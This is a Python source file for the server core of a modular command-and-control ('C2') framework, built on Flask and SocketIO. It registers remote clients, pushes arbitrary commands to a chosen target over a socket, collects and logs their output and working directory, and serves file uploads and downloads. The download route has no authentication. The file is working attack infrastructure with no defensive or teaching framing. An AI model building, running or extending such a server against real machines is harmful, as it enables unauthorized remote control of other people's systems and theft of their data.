# server/server_core.py
import logging
from flask import Flask, request, jsonify, send_from_directory
from flask_socketio import SocketIO
from flask_cors import CORS

from .config import Config
from .utils import require_auth
from .managers.client_manager import ClientManager
from .managers.command_manager import CommandManager
from .managers.file_manager import FileManager

class C2Server:
    def __init__(self):
        # 1. Setup Environment
        Config.init_dirs()
        
        # 2. Init Flask & SocketIO
        self.app = Flask(__name__)
        self.app.config['SECRET_KEY'] = Config.SECRET_KEY
        self.app.config['UPLOAD_FOLDER'] = Config.UPLOAD_FOLDER
        
        # Enable CORS for Web/Sidebar integration
        CORS(self.app, resources={r"/*": {"origins": "*", "allow_headers": ["Content-Type", "X-Auth-Token"]}})
        
        self.socketio = SocketIO(self.app, cors_allowed_origins="*", async_mode='threading', max_http_buffer_size=100*1024*1024)

        # 3. Instantiate Managers
        self.client_mgr = ClientManager(Config.CLIENTS_DB)
        self.cmd_mgr = CommandManager()
        self.file_mgr = FileManager(Config.UPLOAD_FOLDER)

        # 4. Bind Routes & Events
        self._register_routes()
        self._register_socket_events()

    def _register_routes(self):
        
        # --- Client Management APIs ---
        @self.app.route('/api/clients', methods=['GET', 'OPTIONS'])
        @require_auth
        def api_clients():
            """Return list of all clients."""
            return jsonify(self.client_mgr.get_all_clients())

        @self.app.route('/api/history/<target>', methods=['GET', 'OPTIONS'])
        @require_auth
        def api_history(target):
            """Return logs/history for a specific client from DB."""
            history = self.client_mgr.get_client_history(target)
            return jsonify({"target": target, "history": history})

        # --- LOGS API (Fixed & Updated for Date Range) ---
        @self.app.route('/api/logs', methods=['GET', 'OPTIONS'])
        @require_auth
        def api_global_logs():
            """Get global server logs with filters"""
            limit = request.args.get('limit', default=100, type=int)
            start = request.args.get('start') # YYYY-MM-DD
            end = request.args.get('end')     # YYYY-MM-DD
            
            # تمرير التواريخ للمدير
            logs = self.client_mgr.get_global_logs(limit, start, end)
            return jsonify({"logs": logs})

        # --- Execution APIs ---
        @self.app.route('/api/exec', methods=['POST', 'OPTIONS'])
        @require_auth
        def api_exec():
            """Send a command to a specific target."""
            data = request.json
            target = data.get('target')
            sid = self.client_mgr.get_sid(target)
            
            if sid:
                self.cmd_mgr.prepare_command(target)
                self.socketio.emit('exec_cmd', data, room=sid)
                return jsonify({"status": "sent"})
            return jsonify({"error": "Offline"}), 404

        @self.app.route('/api/get_output/<target>', methods=['GET', 'OPTIONS'])
        @require_auth
        def api_output(target):
            """Poll for the immediate result of the last command."""
            res = self.cmd_mgr.get_result(target)
            if res:
                return jsonify({"status": "ready", "data": res})
            return jsonify({"status": "pending"})

        # --- File Transfer Routes ---
        @self.app.route('/upload', methods=['POST', 'OPTIONS'])
        @require_auth
        def route_upload():
            success, msg = self.file_mgr.save_upload(request.files.get('file'))
            return (msg, 200) if success else (msg, 500)

        @self.app.route('/download/<filename>')
        def route_download(filename):
            return send_from_directory(Config.UPLOAD_FOLDER, filename)

    def _register_socket_events(self):
        
        @self.socketio.on('register')
        def on_register(data):
            self.client_mgr.register_client(request.sid, data, request.remote_addr)
            print(f"[+] Client Online: {data.get('name')}")

        @self.socketio.on('disconnect')
        def on_disconnect():
            name = self.client_mgr.disconnect_client(request.sid)
            if name: print(f"[-] Client Offline: {name}")

        @self.socketio.on('cmd_result')
        def on_result(data):
            client_name = data.get('client')
            output = data.get('output')
            cwd = data.get('cwd')

            # 1. Store in Memory (for immediate API response)
            self.cmd_mgr.store_result(client_name, output, cwd)
            
            # 2. Store in Database (Persistent Log)
            self.client_mgr.log_activity(client_name, "command_output", output)

    def run(self):
        print(f"{'='*50}")
        print(f" MODULAR C2 SERVER RUNNING")
        print(f" Auth Token: {Config.AUTH_TOKEN}")
        print(f" Database:   {Config.CLIENTS_DB}")
        print(f"{'='*50}")
        logging.getLogger('werkzeug').setLevel(logging.ERROR)
        self.socketio.run(self.app, host=Config.HOST, port=Config.PORT)